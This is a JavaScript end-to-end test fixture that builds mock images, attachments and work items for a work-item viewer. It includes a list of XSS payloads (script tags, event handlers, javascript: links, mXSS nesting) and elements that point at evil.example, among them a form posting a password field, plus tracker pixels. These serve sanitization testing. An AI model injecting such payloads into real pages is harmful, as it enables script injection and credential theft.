// E2E 共用的模擬資料（第四階段與 v1.7.1）：圖片、附件、各種工項類型、XSS 內容。全部是測試產生的模擬內容。
import zlib from 'node:zlib';
import { ME, PEOPLE } from '../mock-tfs.mjs';

// ---------------------------------------------------------------- 模擬圖片（PNG）
const CRC = new Int32Array(256).map((_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c; });
const crc32 = (buf) => { let c = -1; for (const b of buf) c = CRC[(c ^ b) & 255] ^ (c >>> 8); return (c ^ -1) >>> 0; };
export function png(w, h, hue = 210, label = 0) {
  const row = w * 3 + 1;
  const raw = Buffer.alloc(row * h);
  for (let y = 0; y < h; y++) {
    raw[y * row] = 0;
    for (let x = 0; x < w; x++) {
      const grid = (x % 80 < 2 || y % 80 < 2) ? 60 : 0;
      const t = x / w;
      const u = y / h;
      const [r, g, b] = hsl((hue + t * 60 + label * 15) % 360, 0.55, 0.35 + u * 0.3);
      const o = y * row + 1 + x * 3;
      raw[o] = Math.min(255, r + grid); raw[o + 1] = Math.min(255, g + grid); raw[o + 2] = Math.min(255, b + grid);
    }
  }
  const chunk = (type, data) => {
    const len = Buffer.alloc(4); len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type), data]);
    const c = Buffer.alloc(4); c.writeUInt32BE(crc32(td));
    return Buffer.concat([len, td, c]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
}
function hsl(h, s, l) {
  const a = s * Math.min(l, 1 - l);
  const f = (n) => { const k = (n + h / 30) % 12; return Math.round(255 * (l - a * Math.max(-1, Math.min(k - 3, 9 - k, 1)))); };
  return [f(0), f(8), f(4)];
}

// ---------------------------------------------------------------- 模擬附件與工項
export const guid = (n) => `00000000-0000-4000-8000-${String(n).padStart(12, '0')}`;
export const attachments = new Map();
const addAtt = (n, name, data, contentType) => { attachments.set(guid(n), { name, data, contentType }); return { guid: guid(n), name, size: data.length }; };
export const A = {
  inline: addAtt(1, 'step1-畫面.png', png(640, 360, 200), 'image/png'),
  shot: addAtt(2, 'screenshot.png', png(1600, 900, 20), 'image/png'),
  diagram: addAtt(3, 'diagram.png', png(420, 260, 140), 'image/png'),
  log1: addAtt(4, 'server.log', Buffer.from(Array.from({ length: 400 }, (_, i) => `2026-12-10 08:${String(i % 60).padStart(2, '0')}:00 INFO 第 ${i + 1} 行 <script>alert(1)</script> 不會被執行`).join('\n')), 'text/plain'),
  log2: addAtt(5, 'server.log', Buffer.from('另一個同名的 server.log\n'), 'text/plain'),
  pdf: addAtt(6, '規格書.pdf', Buffer.from('%PDF-1.4\n% mock\n'), 'application/pdf'),
  zip: addAtt(7, 'tools.zip', Buffer.from('PK\u0005\u0006' + '\0'.repeat(18)), 'application/zip'),
  exe: addAtt(8, 'setup.exe', Buffer.from('MZ mock'), 'application/octet-stream'),
  comment: addAtt(9, 'comment-img.png', png(300, 180, 300), 'image/png'),
  huge: addAtt(10, 'huge-4000x3000.png', png(4000, 3000, 90), 'image/png')
};
export const MISSING = { guid: guid(99), name: 'missing.png', size: 1234 };
export const many = Array.from({ length: 24 }, (_, i) => addAtt(100 + i, `capture-${String(i + 1).padStart(2, '0')}.png`, png(800, 450, (i * 37) % 360, i), 'image/png'));

export const attRel = (a, comment = '') => ({ rel: 'AttachedFile', url: `{base}/_apis/wit/attachments/${a.guid}`, attributes: { name: a.name, resourceSize: a.size, comment, resourceCreatedDate: '2026-12-09T03:00:00Z' } });
export const wiRel = (rel, id) => ({ rel, url: `{base}/_apis/wit/workItems/${id}`, attributes: {} });
export const imgTag = (a, w, h) => `<img src="{base}/_apis/wit/attachments/${a.guid}?fileName=${encodeURIComponent(a.name)}"${w ? ` width="${w}" height="${h}"` : ''} alt="${a.name}">`;
export const DATA_IMG = `data:image/png;base64,${png(120, 60, 50).toString('base64')}`;

export const base = (id, extra) => ({
  id, project: 'WebShop', state: '作用中', changed: '2026-12-10T07:30:00Z', created: '2026-11-02T02:00:00Z', priority: 2,
  assignedTo: ME, createdBy: PEOPLE[1], iteration: 'WebShop\\Release 2\\Sprint 3', area: 'WebShop\\前端', tags: 'UI; 客戶回報', ...extra
});

export const XSS = [
  '<script>window.__xss = "script"</script>',
  '<img src=x onerror="window.__xss=\'onerror\'">',
  '<a href="javascript:window.__xss=\'js-href\'">點我（javascript: 連結）</a>',
  '<a href="JaVaScRiPt:window.__xss=1">大小寫混合</a>',
  '<a href="&#106;avascript:window.__xss=2">實體編碼</a>',
  '<a href="data:text/html,<script>window.__xss=3</script>">data 連結</a>',
  '<a href="vbscript:msgbox(1)">vbscript</a>',
  '<iframe src="https://evil.example/"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
  '<svg onload="window.__xss=\'svg\'"><circle r="5"/></svg>',
  '<math><mtext><table><mglyph><style><img src=x onerror="window.__xss=\'mxss\'"></style></mglyph></table></mtext></math>',
  '<form action="https://evil.example/"><input name="pw" value="x"><button>送出</button></form>',
  '<div style="background:url(https://tracker.example/p.gif)">背景追蹤</div>',
  '<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999;background:red">覆蓋整個畫面</div>',
  '<p style="color:expression(alert(1))">expression</p>',
  '<style>body{display:none}</style>',
  '<link rel="stylesheet" href="https://evil.example/x.css">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
  '<base href="https://evil.example/">',
  '<img src="https://tracker.example/pixel.gif" width="1" height="1">',
  '<p onclick="window.__xss=\'click\'" onmouseover="window.__xss=\'over\'">事件屬性</p>',
  '<details open ontoggle="window.__xss=\'toggle\'"><summary>ontoggle</summary>內容</details>',
  '<a href="https://example.com/ok" target="_blank" rel="opener">正常連結</a>',
  '<p>正常文字 <b>粗體</b> <i>斜體</i> <u>底線</u></p>'
].join('\n');

export const RICH_DESC = `
<h2>問題摘要</h2>
<p>使用者在<b>結帳頁</b>按下「送出」後，<span style="color:#cc0000">畫面停住沒有回應</span>，<i>約 30 秒</i>後出現逾時。<u>只發生在 Edge</u>。</p>
<ul><li>影響約 <b>3%</b> 訂單</li><li>相關工項：<a href="{base}/WebShop/_workitems/edit/9002">#9002 調查結帳 API 逾時</a></li><li>外部參考：<a href="https://example.com/checkout-spec">結帳規格</a>、<a href="mailto:qa@example.com">聯絡 QA</a></li></ul>
<ol><li>第一步</li><li>第二步<ol><li>巢狀項目</li></ol></li></ol>
<table border="1" width="900"><tr><th>瀏覽器</th><th>版本</th><th>結果</th><th>備註（很長的欄位內容，確認表格可以獨立水平捲動而不撐開側邊欄）</th></tr>
<tr><td>Edge</td><td>131</td><td style="background-color:#ffd6d6">失敗</td><td>逾時 30 秒</td></tr>
<tr><td>Chrome</td><td>131</td><td style="background-color:#d6ffd6">成功</td><td>—</td></tr></table>
<pre><code>POST /api/checkout HTTP/1.1
Content-Type: application/json
{"orderId": 123456, "items": [{"sku": "A-001", "qty": 2}], "coupon": null, "note": "非常長的一行程式碼用來確認程式碼區塊可以水平捲動而不是撐開整個面板"}</code></pre>
<p>步驟一截圖：</p>${imgTag(A.inline, 640, 360)}
<p>內嵌（data:）圖片：<img src="${DATA_IMG}" alt="data 圖片"></p>
<p>外部圖片（不應自動載入）：<img src="https://tracker.example/banner.png" alt="外部圖片" width="400" height="120"></p>
<p><font color="#000000">原本是黑色的字（深色主題要自動調整成看得見）</font> 與 <span style="background-color:#000000;color:#000001">黑底黑字</span></p>`;

export function phase4Items() {
  const comments = [
    { id: 1, text: '<p>我也遇到，<b>Edge 131</b> 才會發生。</p>', createdBy: PEOPLE[1], createdDate: '2026-12-08T02:00:00Z' },
    { id: 2, text: `<p>附上截圖：</p>${imgTag(A.comment, 300, 180)}`, createdBy: PEOPLE[3], createdDate: '2026-12-08T05:30:00Z', modifiedDate: '2026-12-08T06:10:00Z', modifiedBy: PEOPLE[3] },
    { id: 3, text: '<p>XSS 測試留言 <img src=x onerror="window.__xss=\'comment\'"><a href="javascript:window.__xss=9">連結</a><script>window.__xss="c"</script></p>', createdBy: PEOPLE[2], createdDate: '2026-12-09T01:00:00Z' },
    { id: 4, text: '<p>已修正，請協助驗證。</p>', createdBy: ME, createdDate: '2026-12-10T03:00:00Z' }
  ];
  const lots = Array.from({ length: 63 }, (_, i) => ({ id: 100 + i, text: `<p>第 ${i + 1} 則討論</p>`, createdBy: PEOPLE[i % 4], createdDate: new Date(Date.UTC(2026, 10, 1) + i * 3600000).toISOString() }));
  return [
    base(9001, {
      type: 'Bug', title: '結帳頁送出後畫面停住（Edge）', description: RICH_DESC,
      reproSteps: '<ol><li>登入會員</li><li>加入商品到購物車</li><li>在結帳頁按「送出」</li></ol><p><b>預期</b>：顯示訂單完成頁；<b>實際</b>：畫面停住。</p>',
      systemInfo: '<p>Windows 11 23H2、Edge 131.0、解析度 1920×1080</p>',
      fields: { 'System.Parent': 9003, 'Custom.Customer': '大型零售客戶 A', 'Microsoft.VSTS.Common.Severity': '2 - High', 'Custom.BusinessImpact': '<p>影響<b>週末促銷</b>營收。</p>', 'System.Reason': '已核准' },
      relations: [
        wiRel('System.LinkTypes.Hierarchy-Reverse', 9003), wiRel('System.LinkTypes.Hierarchy-Forward', 9004),
        wiRel('System.LinkTypes.Related', 9002), wiRel('System.LinkTypes.Dependency-Reverse', 9005), wiRel('System.LinkTypes.Duplicate-Forward', 99999),
        attRel(A.shot, '錯誤畫面'), attRel(A.diagram), attRel(A.log1, '伺服器紀錄'), attRel(A.log2), attRel(A.pdf), attRel(A.zip), attRel(A.exe), attRel(MISSING),
        { rel: 'AttachedFile', url: 'https://evil.example/_apis/wit/attachments/' + guid(1), attributes: { name: '外部附件.png', resourceSize: 10 } },
        { rel: 'Hyperlink', url: 'https://example.com/checkout-spec', attributes: { comment: '結帳規格文件' } },
        { rel: 'Hyperlink', url: 'javascript:alert(1)', attributes: {} },
        { rel: 'ArtifactLink', url: 'vstfs:///Git/Commit/abc%2Fdef', attributes: { name: 'Fixed in Commit' } }
      ],
      comments
    }),
    base(9002, { type: 'Task', title: '調查結帳 API 逾時', description: '<p>檢查 API Gateway 與資料庫連線池。</p>', relations: [wiRel('System.LinkTypes.Related', 9001), wiRel('System.LinkTypes.Hierarchy-Reverse', 9003)], fields: { 'Microsoft.VSTS.Scheduling.RemainingWork': 6 } }),
    base(9003, { type: 'Feature', title: '結帳流程改版', state: '作用中', description: '<p>新版結帳流程。</p>', acceptance: '<ul><li>三步驟內完成結帳</li><li>支援 Edge／Chrome／Safari</li></ul>', relations: [wiRel('System.LinkTypes.Hierarchy-Forward', 9001), wiRel('System.LinkTypes.Hierarchy-Forward', 9002)] }),
    base(9004, { project: 'ERP', type: '需求', title: '訂單逾時自動重試（需求）', iteration: 'ERP\\Release 1\\Sprint 1', area: 'ERP\\後端', description: '<p>需求說明：逾時時自動重試一次。</p>', acceptance: '<p>重試後仍失敗要顯示明確訊息。</p>', relations: [wiRel('System.LinkTypes.Hierarchy-Reverse', 9001)], comments: lots }),
    base(9005, { type: 'Task', title: '機密：付款閘道設定', forbidden: true }),
    base(9006, { project: 'Infra', type: '維運工單', title: '自訂類型：主機憑證更新', iteration: 'Infra\\Release 1\\Sprint 1', area: 'Infra\\維運', description: '<p>更新 <code>*.example.com</code> 憑證。</p>', fields: { 'Custom.BusinessImpact': '<p>憑證過期會造成<b>全站無法連線</b>。</p>', 'Custom.Customer': '內部' } }),
    base(9010, { type: 'Task', title: 'XSS 測試內容', description: XSS, reproSteps: '' }),
    base(9011, { type: 'Task', title: '大量圖片與超大圖片', description: `<p>超大圖片（4000×3000）：</p>${imgTag(A.huge, 4000, 3000)}${many.map((a, i) => `<p>第 ${i + 1} 張</p>${imgTag(a, 800, 450)}`).join('')}`, relations: many.slice(0, 6).map((a) => attRel(a)) })
  ];
}

